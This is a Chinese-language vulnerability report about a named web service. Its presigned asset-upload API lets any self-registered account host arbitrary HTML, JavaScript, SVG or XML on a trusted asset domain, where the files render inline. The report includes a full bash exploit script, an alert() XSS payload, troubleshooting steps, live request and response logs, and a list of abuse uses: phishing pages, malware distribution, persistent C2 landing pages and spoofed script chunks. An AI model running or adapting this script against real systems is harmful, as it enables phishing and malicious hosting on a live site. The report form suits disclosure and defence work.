# 预签名直传任意 MIME → 受信资产域按声明头内联渲染（HTML/JS/SVG/XML）

来源：finding_id=2（首轮）+ finding_id=5（MIME 矩阵复验）/ task#1，目标 https://maolong.da-ai.cc（2026-11-03 实测）。

## 0. 结论

资产上传接口三段式：

```
POST /api/v1/assets/upload-policy  → 服务端签发 TOS 预签名 PUT（object_key 沿用客户端 file_name）
PUT  <upload_url 原样 + 头回填>     → 文件写入对象存储
POST /api/v1/assets/complete       → 登记资产，mime_type 原样保持声明值
GET  https://daai-asset.da-ai.vip/<object_key>（无凭据）
     → 200 Content-Type: <声明值>, Content-Disposition: inline, 无 CSP / 无 X-Content-Type-Options
     → 浏览器按声明类型解析：text/html 执行脚本、application/javascript 当 JS、image/svg+xml 渲染 SVG
```

服务端不校验真实类型、不做类型探测或兜底：`asset_type=image` 也接受 `text/html`，`file_name` 原样进入 object_key，扩展名长度不限（10/11 位乱扩展名同样按声明头返回）。
任何自助注册账号都能在受信品牌域上公开托管任意 HTML/JS/SVG/XML——钓鱼页、XSS 载体、伪造前端 chunk、跳板、任意文件分发。
另外 `is_public=false` 只是元数据，资产域匿名 GET 一律 200，与"非公开"语义矛盾。

边界：资产域 `daai-asset.da-ai.vip` 与主站 `maolong.da-ai.cc` **不同源**，且资产 API 无 CORS
（响应无 `Access-Control-Allow-Origin`），托管脚本 fetch 主站 API 会被浏览器挡；要窃取主站会话需有位置
把该 URL 嵌进主站 DOM 或诱导用户在该域交互。主影响为钓鱼/挂马/任意静态托管，而非 API 数据外带。

## 1. 前置条件

- 任一自助注册账号的 `access_token`。注册开放，临时邮箱可用，两处 `purpose` 都必须是 `auth`：
  1) `POST /api/v1/auth/send-email-code {"email","purpose":"auth"}`
  2) `POST /api/v1/auth/login-or-register-by-email-code {"email","code","purpose":"auth"}` → `access_token`
- 一个 payload 文件，例如：

```html
<html><body><h1>I15-OWNED-1750000000</h1><script>alert(document.domain)</script></body></html>
```

- 本机有 HTTP 代理时一律加 `--noproxy '*'`。

## 2. 完整复现脚本

```bash
#!/usr/bin/env bash
# usage: ./presigned_html_upload_xss.sh <email> <email_code> [payload.html]
set -euo pipefail
BASE=https://maolong.da-ai.cc
ASSET=https://daai-asset.da-ai.vip
EMAIL=${1:?email}
CODE=${2:?email code}
FILE=${3:-probe.html}
NAME=$(basename "$FILE")
C="curl -sS --noproxy *"

# 0) 取 token（两处 purpose 都必须是 auth）
TOKEN=$($C -H 'Content-Type: application/json' -X POST "$BASE/api/v1/auth/login-or-register-by-email-code" \
  -d "{\"email\":\"$EMAIL\",\"code\":\"$CODE\",\"purpose\":\"auth\"}" | jq -r '.access_token')
[ "$TOKEN" != "null" ] || { echo "login failed"; exit 1; }
AUTH="Authorization: Bearer $TOKEN"

# 1) 现算 size/hash 并申请预签名（mime 和扩展名都走 text/html）
SIZE=$(stat -c%s "$FILE")
HASH=$(sha256sum "$FILE" | cut -d' ' -f1)
POLICY=$($C -H "$AUTH" -H 'Content-Type: application/json' -X POST "$BASE/api/v1/assets/upload-policy" \
  -d "{\"file_name\":\"$NAME\",\"mime_type\":\"text/html\",\"file_size\":$SIZE,\"asset_type\":\"image\",\"purpose\":\"batch_input\",\"content_hash\":\"$HASH\"}")
echo "$POLICY" > policy.json
AID=$(echo "$POLICY" | jq -r '.asset_id')
KEY=$(echo "$POLICY" | jq -r '.object_key')
URL=$(echo "$POLICY" | jq -r '.upload_url')
[ "$AID" != "null" ] && [ "$URL" != "null" ] || { echo "policy failed: $POLICY"; exit 1; }

# 2) PUT 到对象存储，头必须按 policy 原样回填
$C -X PUT --data-binary "@$FILE" -D up.hdr \
  -H 'Content-Type: text/html' \
  -H 'Cache-Control: public, max-age=604800' \
  -H 'Content-Disposition: inline' "$URL" > /dev/null
grep -qi '^HTTP/[0-9.]* 200' up.hdr || { echo "PUT failed"; cat up.hdr; exit 1; }
ETAG=$(grep -i '^etag:' up.hdr | tr -d '\r' | cut -d' ' -f2-)

# 3) complete 登记
$C -H "$AUTH" -H 'Content-Type: application/json' -X POST "$BASE/api/v1/assets/complete" \
  -d "{\"asset_id\":\"$AID\",\"file_name\":\"$NAME\",\"etag\":$ETAG}" > complete.json
cat complete.json

# 4) 匿名回读验证
PUB="$ASSET/$KEY"
echo "PUBLIC: $PUB"
$C -D readback.hdr -o readback.body "$PUB"
grep -iE '^(content-type|content-disposition|etag|csp|content-security|x-content-type)' readback.hdr
cmp -s "$FILE" readback.body && echo "BODY IDENTICAL" || echo "BODY DIFFERS"
```

## 3. 判据

四条全中才算成立：

1. `upload-policy` 200，`object_key` 保留 `file_name`，`upload_url` 含签名参数（`X-Tos-Signature`）；
2. `PUT` 200 且响应头返回 `ETag`；
3. `complete` 200，`upload_status":"completed"`、`mime_type` 等于声明值；
4. 无 Authorization/Cookie 的 GET 返回 `200` + `Content-Type` 等于声明值 + `Content-Disposition: inline`
   + 无 `Content-Security-Policy` / `X-Content-Type-Options`，且 `Etag` 与第 2 步一致（排除缓存伪造）。

第 4 步的 Etag 一致性很关键：仅凭"能 GET 到 HTML"不足以说明是本轮写入，必须对齐。

## 4. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| PUT 403 `SignatureDoesNotMatch` | `Content-Type` / `Cache-Control` / `Content-Disposition` 没原样回填，或 `file_size`/`content_hash` 与文件不符 |
| upload-policy 401 | 少了 `Authorization: Bearer`，或 token 过期 |
| upload-policy 400/403 | `content_hash` 不是真 sha256（用 `sha256sum` 现算）；`upload_url` 有时效，重签 |
| GET 回来 `application/octet-stream` | `file_name` 扩展名与声明 `mime_type` 不匹配，对象存储按扩展名定 MIME |
| 匿名 GET 404 | `complete` 没成功（资产未登记），或 `object_key` 拼错 |
| complete 400 | `etag` 少了引号 / 传了错误对象的 ETag |
| 覆盖同名对象后读到旧内容 | 资产域走 CDN 缓存（`x-bdcdn-cache-status: HIT`），换 object_key |

## 5. 实机回显（2026-11-03 17:38 UTC，finding_id=2）

```
POST /api/v1/assets/upload-policy  {"file_name":"probe.html","mime_type":"text/html","file_size":56,
  "asset_type":"image","purpose":"batch_input","content_hash":"<sha256>"}
→ 200 {asset_id: c8dd7fd5-..., object_key: users/<uid>/assets/c8dd7fd5-....html,
       upload_url: https://daai.tos-cn-guangzhou.volces.com/...?X-Tos-Signature=...}

PUT <upload_url>  Content-Type: text/html / Cache-Control: public, max-age=604800 / Content-Disposition: inline
→ 200, Etag: "6d1c7e24afd4a0f8b892202eea0d8585"

POST /api/v1/assets/complete {"asset_id":"c8dd7fd5-...","file_name":"probe.html","etag":"6d1c7e24..."}
→ 200 {"id":"c8dd7fd5-...","mime_type":"text/html","upload_status":"completed"}

GET https://daai-asset.da-ai.vip/users/b913540c-..../assets/c8dd7fd5-....html   (无 Cookie/Token)
→ 200
  Content-Type: text/html
  Content-Disposition: inline
  Content-Length: 56
  Etag: "6d1c7e24afd4a0f8b892202eea0d8585"
  (无 CSP / 无 X-Content-Type-Options)
  <html><body><h1>I15-OWNED-1793727484</h1></body></html>

GET /api/v1/assets (Bearer)
→ 200 {"items":[{...,"is_public":false,"preview_url":"https://daai-asset.da-ai.vip/users/.../....html"}]}
```

## 6. 影响与延伸

- 品牌域钓鱼：`daai-asset.da-ai.vip` 是受信资产域（且与 API 同属 `da-ai.vip` 父域），链接不易被用户怀疑；可原样托管登录仿站、伪装成更新包/对账单的下载页。
- 存储型 XSS 载体：任何把资产 URL 直接塞进主站 `innerHTML` / iframe / 富文本的展示位都可能升级成主站执行。
- 持久化：对象长期有效（Cache-Control 7 天、无删除），可作持久 C2 落地页/外带中继。
- 伪前端资源：`application/javascript` 可执行，可冒充同父域下的 chunk/统计脚本（注意主站是否直接引用资产域）。
- 隐蔽性误判：`is_public=false` 不代表私有，审核/脱敏流程里不要把它当访问控制。

## 7. MIME 矩阵 / 扩展名长度 / CORS 边界（finding_id=5 复验，2026-11-03）

同一三段式链路，仅改 `file_name` 扩展名与上传 `Content-Type`，服务端全部原样保留，资产域按声明头返回，实测矩阵：

| object 扩展名 | 上传 Content-Type | 匿名 GET 结果 |
|---|---|---|
| `.html` | `text/html` | 200 `text/html` len=85，脚本内容原样返回，`x-bdcdn-cache-status: HIT` |
| `.abcdefghij`（10 位乱扩展名） | `text/html` | 200 `text/html` len=85（`anon_e11.hdr`） |
| `.abcdefghij`（10 位乱扩展名） | `application/javascript` | 200 `application/javascript` len=85（`anon_ext10.hdr`） |
| `.xml` | `text/xml` | 200 `text/xml` |
| `.svg` | `image/svg+xml` | 200 `image/svg+xml` |

结论：扩展名不受白名单与长度限制（10/11 位均可行），服务端不做类型探测、也不在未知扩展名时兜底 `application/octet-stream`；MIME 完全由上传时声明的 `Content-Type` 决定。真正的失败形态只有「扩展名与声明值不匹配」。

CORS 判定：资产 API 响应不带 `Access-Control-Allow-Origin`，托管页里的 `fetch('https://maolong.da-ai.cc/api/v1/...')` 会被浏览器按跨源拦截（无凭据请求也拿不到响应体）。因此不要期望用托管脚本直接外带 API 数据；它的价值在钓鱼/挂马/伪造静态资源和任意文件分发。

复验产物：`/opt/artex/data/tasks/1/i35/{pol_e11.txt,comp_e11.json,anon_e11.hdr,anon_ext10.hdr,anon_ov.hdr}`。